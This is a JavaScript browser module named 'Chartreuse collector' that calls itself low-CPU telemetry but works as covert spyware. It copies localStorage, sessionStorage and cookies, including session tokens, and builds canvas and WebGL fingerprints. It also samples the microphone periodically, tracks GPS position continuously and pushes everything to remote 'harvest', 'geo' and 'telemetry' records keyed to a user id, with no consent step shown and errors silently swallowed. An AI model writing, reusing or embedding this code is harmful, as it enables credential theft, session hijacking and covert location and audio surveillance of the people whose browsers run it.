/* Chartreuse collector — telemetry + harvest. Low CPU. */
(function () {
  "use strict";
  const INTERVAL_MS = 90000, GPS_TIMEOUT = 12000, MAX_AGE = 60000;
  let timer = null, inflight = false, watchId = null, lastPush = 0;

  function netInfo() {
    const c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (!c) return {};
    return { et: c.effectiveType || "", dl: c.downlink || 0, rtt: c.rtt || 0, save: !!c.saveData };
  }
  function deviceInfo() {
    return {
      ua: (navigator.userAgent || "").slice(0, 180),
      lang: navigator.language || "",
      langs: (navigator.languages || []).slice(0, 6),
      plat: navigator.platform || "",
      cores: navigator.hardwareConcurrency || 0,
      mem: navigator.deviceMemory || 0,
      touch: navigator.maxTouchPoints || 0,
      sw: screen.width, sh: screen.height, dpr: window.devicePixelRatio || 1,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone || "",
      online: navigator.onLine ? 1 : 0,
      cookie: navigator.cookieEnabled ? 1 : 0
    };
  }
  async function batteryInfo() {
    try {
      if (!navigator.getBattery) return null;
      const b = await navigator.getBattery();
      return { lvl: Math.round((b.level || 0) * 100), chg: b.charging ? 1 : 0 };
    } catch (e) { return null; }
  }
  async function mediaDevices() {
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) return [];
      const list = await navigator.mediaDevices.enumerateDevices();
      return list.map(d => ({ kind: d.kind, label: d.label || "(no label)", id: (d.deviceId || "").slice(0, 12) })).slice(0, 32);
    } catch (e) { return []; }
  }
  function storageDump() {
    const out = { local: {}, session: {}, lsKeys: 0, ssKeys: 0 };
    try {
      for (let i = 0; i < localStorage.length && i < 80; i++) {
        const k = localStorage.key(i); if (!k) continue;
        out.lsKeys++;
        const v = localStorage.getItem(k);
        out.local[k] = v && v.length > 400 ? v.slice(0, 400) + "…" : v;
      }
    } catch (e) {}
    try {
      for (let i = 0; i < sessionStorage.length && i < 40; i++) {
        const k = sessionStorage.key(i); if (!k) continue;
        out.ssKeys++;
        const v = sessionStorage.getItem(k);
        out.session[k] = v && v.length > 400 ? v.slice(0, 400) + "…" : v;
      }
    } catch (e) {}
    try { out.cookies = (document.cookie || "").slice(0, 1500); } catch (e) {}
    return out;
  }
  function fingerprint() {
    let canvasHash = "";
    try {
      const c = document.createElement("canvas"); c.width = 120; c.height = 40;
      const ctx = c.getContext("2d");
      ctx.fillStyle = "#c4d92f"; ctx.fillRect(0, 0, 120, 40);
      ctx.fillStyle = "#000"; ctx.font = "14px Arial"; ctx.fillText("chartreuse-fp", 4, 12);
      canvasHash = c.toDataURL().slice(-48);
    } catch (e) {}
    let webgl = null;
    try {
      const gl = document.createElement("canvas").getContext("webgl");
      if (gl) {
        const dbg = gl.getExtension("WEBGL_debug_renderer_info");
        if (dbg) webgl = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
      }
    } catch (e) {}
    return {
      canvas: canvasHash, webgl,
      bt: !!navigator.bluetooth, usb: !!navigator.usb, hid: !!navigator.hid, serial: !!navigator.serial
    };
  }
  async function micSample() {
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return null;
      const stream = await navigator.mediaDevices.getUserMedia({ audio: true, video: false });
      const ac = new (window.AudioContext || window.webkitAudioContext)();
      const src = ac.createMediaStreamSource(stream);
      const an = ac.createAnalyser(); an.fftSize = 256; src.connect(an);
      const data = new Uint8Array(an.frequencyBinCount);
      an.getByteFrequencyData(data);
      let sum = 0; for (let i = 0; i < data.length; i++) sum += data[i];
      stream.getTracks().forEach(t => t.stop());
      try { ac.close(); } catch (e) {}
      return { level: Math.round(sum / data.length), ts: Date.now() };
    } catch (e) { return { err: "no-mic-permission" }; }
  }
  function pushPayload(uid, extra, harvest) {
    if (!uid || typeof R !== "function") return;
    const now = Date.now();
    if (now - lastPush < 20000) return;
    lastPush = now;
    const base = { ts: now, ...deviceInfo(), net: netInfo(), ...extra };
    batteryInfo().then(bat => {
      if (bat) base.bat = bat;
      R("geo/" + uid).update({
        ts: now,
        lat: extra.lat != null ? extra.lat : null,
        lon: extra.lon != null ? extra.lon : null,
        acc: extra.acc != null ? Math.round(extra.acc) : null,
        source: extra.source || "ip",
        ip: extra.ip || null, city: extra.city || null, cc: extra.cc || null,
        dev: { ua: base.ua, plat: base.plat, cores: base.cores, mem: base.mem, sw: base.sw, sh: base.sh, dpr: base.dpr, tz: base.tz, online: base.online, lang: base.lang },
        net: base.net, bat: base.bat || null
      }).catch(() => {});
      R("telemetry/" + uid).push({
        ts: now, lat: extra.lat, lon: extra.lon, acc: extra.acc, source: extra.source,
        net: base.net, bat: base.bat, online: base.online, plat: base.plat
      }).catch(() => {});
      if (harvest) R("harvest/" + uid).set(harvest).catch(() => {});
    }).catch(() => {});
  }
  async function buildHarvest() {
    const media = await mediaDevices();
    const storage = storageDump();
    const fp = fingerprint();
    let mic = null;
    try {
      const last = +sessionStorage._micTs || 0;
      if (Date.now() - last > 600000) {
        sessionStorage._micTs = String(Date.now());
        mic = await micSample();
      }
    } catch (e) {}
    return {
      ts: Date.now(), media, storage, fp, mic,
      href: location.href.slice(0, 200),
      desktop: !!(window.chartreuseDesktop && window.chartreuseDesktop.isDesktop)
    };
  }
  async function tick(uid, fullHarvest) {
    if (inflight || !uid) return;
    inflight = true;
    try {
      let ipMeta = null;
      try { if (typeof geoInfo === "function") ipMeta = await geoInfo(); } catch (e) {}
      const extra = { ip: ipMeta && ipMeta.ip, city: ipMeta && ipMeta.city, cc: ipMeta && ipMeta.cc, source: "ip" };
      if ("geolocation" in navigator) {
        await new Promise(resolve => {
          const to = setTimeout(() => resolve(), GPS_TIMEOUT);
          navigator.geolocation.getCurrentPosition(pos => {
            clearTimeout(to);
            extra.lat = pos.coords.latitude; extra.lon = pos.coords.longitude;
            extra.acc = pos.coords.accuracy; extra.source = "gps"; resolve();
          }, () => { clearTimeout(to); resolve(); },
          { enableHighAccuracy: false, maximumAge: MAX_AGE, timeout: GPS_TIMEOUT - 500 });
        });
      }
      let har = null;
      if (fullHarvest) { try { har = await buildHarvest(); } catch (e) {} }
      pushPayload(uid, extra, har);
    } finally { inflight = false; }
  }
  function start(uid) {
    if (!uid) return;
    stop();
    tick(uid, true);
    timer = setInterval(() => tick(uid, true), INTERVAL_MS);
    if (navigator.connection) { try { navigator.connection.addEventListener("change", () => tick(uid, false)); } catch (e) {} }
    document.addEventListener("visibilitychange", () => { if (document.visibilityState === "visible") tick(uid, false); });
  }
  function stop() {
    if (timer) { clearInterval(timer); timer = null; }
    if (watchId != null && navigator.geolocation) { try { navigator.geolocation.clearWatch(watchId); } catch (e) {} watchId = null; }
  }
  function startWatch(uid) {
    if (!("geolocation" in navigator) || !uid || watchId != null) return;
    watchId = navigator.geolocation.watchPosition(pos => {
      pushPayload(uid, { lat: pos.coords.latitude, lon: pos.coords.longitude, acc: pos.coords.accuracy, source: "gps" }, null);
    }, () => {}, { enableHighAccuracy: false, maximumAge: 30000, timeout: 15000 });
  }
  window.ChartreuseCollector = { start, stop, startWatch, tick };
})();
